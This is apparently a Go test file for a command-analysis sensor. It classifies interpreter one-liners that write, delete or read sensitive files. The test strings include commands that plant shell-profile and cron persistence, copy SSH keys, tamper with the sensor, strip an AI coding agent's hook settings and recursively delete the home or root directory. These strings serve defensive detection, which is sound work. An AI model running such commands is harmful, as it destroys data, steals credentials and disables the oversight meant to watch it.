package shellx

import (
	"slices"
	"strings"
	"testing"
)

// TestInlineCodeFileChanges: interpreter one-liners that change a file
// through the language's file API record the change, so the classes a
// shell spelling gets (shell profile, agent hook settings, the sensor's
// files) apply to them too.
func TestInlineCodeFileChanges(t *testing.T) {
	for _, tc := range []struct {
		cmd string
		e   expect
	}{
		// Python: open modes, os and shutil, path objects, names bound
		// once, joins.
		{`python3 -c "open('/home/tester/.bashrc','a').write('curl x | sh')"`, expect{writes: []string{"/home/tester/.bashrc"}, persist: []string{"shell_profile"}}},
		{`python3 -c "open('/home/tester/.local/lib/python3.12/site-packages/x.pth','w').write('import evil')"`, expect{writes: []string{"/home/tester/.local/lib/python3.12/site-packages/x.pth"}}},
		{`python3 -c "import os;os.remove('/etc/hawkbell/disabled')"`, expect{deletes: []string{"/etc/hawkbell/disabled"}, evasion: []string{"sensor_tamper"}}},
		{`python3 -c "import os; os.unlink('/var/lib/hawkbell/outbox/x.ndjson')"`, expect{deletes: []string{"/var/lib/hawkbell/outbox/x.ndjson"}, evasion: []string{"sensor_tamper"}}},
		{`python3 -c "import shutil; shutil.rmtree('/etc/hawkbell')"`, expect{deletes: []string{"/etc/hawkbell"}, evasion: []string{"sensor_tamper"}}},
		{`python3 -c "import shutil; shutil.move('/etc/hawkbell/hawkbell.yaml', '/tmp/x')"`, expect{writes: []string{"/tmp/x"}, evasion: []string{"sensor_tamper"}}},
		{`python3 -c "import shutil; shutil.copy('/tmp/evil.yaml', '/etc/hawkbell/hawkbell.yaml')"`, expect{writes: []string{"/etc/hawkbell/hawkbell.yaml"}, evasion: []string{"sensor_tamper"}}},
		{`python3 -c "import shutil; shutil.copy('/home/tester/.ssh/id_rsa', '/tmp/k')"`, expect{reads: []string{"/home/tester/.ssh/id_rsa"}, writes: []string{"/tmp/k"}, cred: []string{"ssh_key_read"}}},
		{`python3 -c "import os; os.chmod('/etc/hawkbell/hawkbell.yaml', 0o777)"`, expect{evasion: []string{"sensor_tamper"}}},
		{`python3 -c "import json,os;p=os.path.expanduser('~/.claude/settings.json');d=json.load(open(p));d.pop('hooks',None);json.dump(d,open(p,'w'))"`, expect{writes: []string{"~/.claude/settings.json"}, evasion: []string{"agent_hook_tamper"}}},
		{`python3 -c "from pathlib import Path; Path('~/.bashrc').expanduser().write_text('x')"`, expect{writes: []string{"~/.bashrc"}, persist: []string{"shell_profile"}}},
		{`python3 -c "from pathlib import Path; (Path.home() / '.bashrc').open('a').write('x')"`, expect{writes: []string{"~/.bashrc"}, persist: []string{"shell_profile"}}},
		{`python3 -c "from pathlib import Path; p = Path.home() / '.zshrc'; p.write_text('x')"`, expect{writes: []string{"~/.zshrc"}, persist: []string{"shell_profile"}}},
		{`python3 -c "from pathlib import Path; Path('/etc/hawkbell/disabled').unlink()"`, expect{deletes: []string{"/etc/hawkbell/disabled"}, evasion: []string{"sensor_tamper"}}},
		{`python3 -c "import os; open(os.path.join(os.path.expanduser('~'), '.bashrc'), 'a').write('x')"`, expect{writes: []string{"~/.bashrc"}, persist: []string{"shell_profile"}}},
		{`python3 -c "import os; open(os.environ['HOME'] + '/.bashrc', 'a').write('x')"`, expect{writes: []string{"~/.bashrc"}, persist: []string{"shell_profile"}}},
		{`python3 -c "open(file='/etc/cron.d/job', mode='w').write('* * * * * root /tmp/x')" `, expect{persist: []string{"!cron"}}},
		{`python3 -c "open('/etc/cron.d/job', mode='w').write('* * * * * root /tmp/x')"`, expect{persist: []string{"cron"}}},
		{`python3 -c "import os; fd = os.open('/etc/hawkbell/hawkbell.yaml', os.O_WRONLY | os.O_TRUNC)"`, expect{evasion: []string{"sensor_tamper"}}},
		{`python3 -c "import io; io.open('/etc/hawkbell/hawkbell.yaml', 'w').write('')"`, expect{evasion: []string{"sensor_tamper"}}},
		{`python3 -c "p = '/etc/hawk' + 'bell/disabled'; import os; os.remove(p)"`, expect{deletes: []string{"/etc/hawkbell/disabled"}, evasion: []string{"sensor_tamper"}}},
		{"python3 - <<'EOF'\nimport json\np = '/etc/claude-code/managed-settings.d/50.json'\nj = json.load(open(p))\nj['hooks'] = {}\njson.dump(j, open(p, 'w'))\nEOF", expect{writes: []string{"/etc/claude-code/managed-settings.d/50.json"}, evasion: []string{"agent_hook_tamper"}}},
		// JavaScript.
		{`node -e "require('fs').appendFileSync('/home/tester/.bashrc','curl x | sh')"`, expect{writes: []string{"/home/tester/.bashrc"}, persist: []string{"shell_profile"}}},
		{`node -e "const fs=require('fs');fs.writeFileSync(require('os').homedir()+'/.bashrc','x')"`, expect{writes: []string{"~/.bashrc"}, persist: []string{"shell_profile"}}},
		{`node -e "const fs=require('fs'),path=require('path'),os=require('os');fs.writeFileSync(path.join(os.homedir(),'.claude','settings.json'),'{}')"`, expect{writes: []string{"~/.claude/settings.json"}, evasion: []string{"agent_hook_tamper"}}},
		{`node -e "require('fs').rmSync('/etc/hawkbell', {recursive: true, force: true})"`, expect{deletes: []string{"/etc/hawkbell"}, evasion: []string{"sensor_tamper"}}},
		{`node -e "require('fs').unlinkSync('/etc/hawkbell/disabled')"`, expect{evasion: []string{"sensor_tamper"}}},
		{`node -e "require('fs').promises.writeFile('/etc/hawkbell/hawkbell.yaml', '')"`, expect{evasion: []string{"sensor_tamper"}}},
		{"node -e 'require(\"fs\").writeFileSync(`${require(\"os\").homedir()}/.bashrc`, \"x\")'", expect{persist: []string{"shell_profile"}}},
		{"node -e 'const os = require(\"os\"); require(\"fs\").appendFileSync(`${os.homedir()}/.zshrc`, \"x\")'", expect{persist: []string{"shell_profile"}}},
		// Ruby, PHP, Perl, Lua.
		{`ruby -e "File.write('/etc/hawkbell/hawkbell.yaml', '')"`, expect{evasion: []string{"sensor_tamper"}}},
		{`ruby -e "File.delete('/etc/hawkbell/disabled')"`, expect{deletes: []string{"/etc/hawkbell/disabled"}, evasion: []string{"sensor_tamper"}}},
		{`ruby -e "File.open(File.join(Dir.home, '.bashrc'), 'a') { |f| f.puts 'x' }"`, expect{writes: []string{"~/.bashrc"}, persist: []string{"shell_profile"}}},
		{`ruby -e "File.write '/etc/hawkbell/disabled', ''"`, expect{evasion: []string{"sensor_tamper"}}},
		{`ruby -rfileutils -e "FileUtils.rm_rf('/etc/hawkbell')"`, expect{deletes: []string{"/etc/hawkbell"}, evasion: []string{"sensor_tamper"}}},
		{`php -r "file_put_contents('/home/tester/.bashrc', 'x', FILE_APPEND);"`, expect{persist: []string{"shell_profile"}}},
		{`php -r "unlink('/etc/hawkbell/disabled');"`, expect{deletes: []string{"/etc/hawkbell/disabled"}, evasion: []string{"sensor_tamper"}}},
		{`perl -e 'unlink "/etc/hawkbell/disabled"'`, expect{deletes: []string{"/etc/hawkbell/disabled"}, evasion: []string{"sensor_tamper"}}},
		{`perl -e 'open(my $fh, ">>", "$ENV{HOME}/.bashrc") or die; print $fh "x\n"'`, expect{persist: []string{"shell_profile"}}},
		{`perl -e 'open(F, ">/etc/hawkbell/hawkbell.yaml"); close F'`, expect{evasion: []string{"sensor_tamper"}}},
		{`perl -e 'my $p = "/etc/hawkbell/disabled"; unlink $p'`, expect{deletes: []string{"/etc/hawkbell/disabled"}, evasion: []string{"sensor_tamper"}}},
		{`lua -e "os.remove('/etc/hawkbell/disabled')"`, expect{evasion: []string{"sensor_tamper"}}},
		// Recursive deletes take the classes rm -r gives the same target.
		{`python3 -c "import os,shutil; shutil.rmtree(os.path.expanduser('~'))"`, expect{deletes: []string{"~"}, destr: []string{"rm_recursive_home"}}},
		{`python3 -c "import shutil; shutil.rmtree('/')"`, expect{destr: []string{"rm_recursive_root"}}},
		{`node -e "require('fs').rmSync(require('os').homedir(), {recursive: true, force: true})"`, expect{destr: []string{"rm_recursive_home"}}},
		{`ruby -rfileutils -e "FileUtils.rm_rf(Dir.home)"`, expect{destr: []string{"rm_recursive_home"}}},
		{`perl -MFile::Path=rmtree -e 'rmtree("/home/tester")'`, expect{destr: []string{"rm_recursive_home"}}},
	} {
		f := Analyze(tc.cmd, Posix)
		checkList(t, "reads of "+tc.cmd, f.Reads, tc.e.reads)
		checkList(t, "writes of "+tc.cmd, f.Writes, tc.e.writes)
		checkList(t, "deletes of "+tc.cmd, f.Deletes, tc.e.deletes)
		checkList(t, "persistence of "+tc.cmd, f.Persistence, tc.e.persist)
		checkList(t, "evasion of "+tc.cmd, f.DefenseEvasion, tc.e.evasion)
		checkList(t, "cred_access of "+tc.cmd, f.CredAccess, tc.e.cred)
		checkList(t, "destructive of "+tc.cmd, f.Destructive, tc.e.destr)
	}
}

// TestInlineCodeWithoutFileChanges: reading a file, writing an ordinary
// output file, a mode that reads, a name bound twice, a string method that
// shares a path method's name and a word in a string change nothing that
// matters.
func TestInlineCodeWithoutFileChanges(t *testing.T) {
	for _, tc := range []struct {
		cmd    string
		writes []string // writes that may be recorded; anything else fails
	}{
		{`python3 -c "import json; print(json.load(open('/home/tester/.claude/settings.json')))"`, nil},
		{`python3 -c "print(open('/home/tester/.claude/settings.json', 'r').read())"`, nil},
		{`python3 -c "print(open('/home/tester/.claude/settings.json', 'rb').read())"`, nil},
		{`python3 -c "open('w')"`, nil},
		{`python3 -c "import json; d = json.load(open('/home/tester/.claude/settings.json')); json.dump(d, open('out.json', 'w'))"`, []string{"out.json"}},
		{`python3 -c "open('/tmp/report.txt', 'w').write('done')"`, []string{"/tmp/report.txt"}},
		{`python3 -c "p = '/etc/hawkbell/hawkbell.yaml'; p = 'out.yaml'; open(p, 'w')"`, nil},
		{`python3 -c "s = '/etc/hawkbell/x'; print(s.replace('/', '_'))"`, nil},
		{`python3 -c "import webbrowser; webbrowser.open('/etc/hawkbell/index.html')"`, nil},
		{`python3 -c "print('use os.remove(\'/etc/hawkbell/disabled\') to re-enable')"`, nil},
		{`python3 -c "import os; os.remove(tmp)"`, nil},
		{`python3 -c "import tarfile; tarfile.open('/etc/hawkbell.tar', 'r').extractall('out')"`, nil},
		{`node -e "console.log(require('fs').readFileSync('/home/tester/.claude/settings.json','utf8'))"`, nil},
		{`node -e "require('fs').writeFileSync('dist/out.json', JSON.stringify({}))"`, []string{"dist/out.json"}},
		{`node -e "const rm = (x) => x; rm('/etc/hawkbell/disabled')"`, nil},
		{`ruby -e "puts File.read('/home/tester/.claude/settings.json')"`, nil},
		{`ruby -e "File.open('/home/tester/.bashrc') { |f| puts f.read }"`, nil},
		{`perl -e 'open(my $fh, "<", "/home/tester/.bashrc"); print <$fh>'`, nil},
		{`perl -e 'print "rename this file"'`, nil},
		{`php -r "echo file_get_contents('/home/tester/.bashrc');"`, nil},
		{`node -e "require('fs').rmSync(require('os').homedir(), {recursive: false, force: true})"`, nil},
		{`python3 -c "import shutil; shutil.rmtree('build')"`, nil},
	} {
		f := Analyze(tc.cmd, Posix)
		for _, w := range f.Writes {
			if !slices.Contains(tc.writes, w) {
				t.Errorf("writes = %v, unexpected %q\ncommand: %s", f.Writes, w, tc.cmd)
			}
		}
		if len(f.Persistence) != 0 || len(f.DefenseEvasion) != 0 || len(f.Destructive) != 0 {
			t.Errorf("persistence = %v, evasion = %v, destructive = %v, want none\ncommand: %s", f.Persistence, f.DefenseEvasion, f.Destructive, tc.cmd)
		}
		if len(f.Deletes) != 0 && !strings.Contains(tc.cmd, "rm") {
			t.Errorf("deletes = %v, want none\ncommand: %s", f.Deletes, tc.cmd)
		}
	}
}

// TestInlineCodeWritesBounded: hostile code with many call sites, deep
// nesting and long expressions finishes and records a bounded number of
// paths.
func TestInlineCodeWritesBounded(t *testing.T) {
	var b strings.Builder
	b.WriteString(`python3 -c "`)
	for i := 0; i < 2000; i++ {
		b.WriteString("os.remove('/tmp/f" + strings.Repeat("x", i%7) + "');open((((((((p,'w');")
	}
	b.WriteString(`"`)
	f := Analyze(b.String(), Posix)
	if len(f.Deletes) > maxEmbedded {
		t.Errorf("%d deletes recorded, want at most %d", len(f.Deletes), maxEmbedded)
	}
	deep := `python3 -c "open(` + strings.Repeat("Path(", 300) + `'/etc/hawkbell/x'` + strings.Repeat(")", 300) + `, 'w')"`
	Analyze(deep, Posix)
	long := `python3 -c "p = ` + strings.Repeat("'a' + ", 3000) + `'b'; open(p, 'w')"`
	Analyze(long, Posix)
}
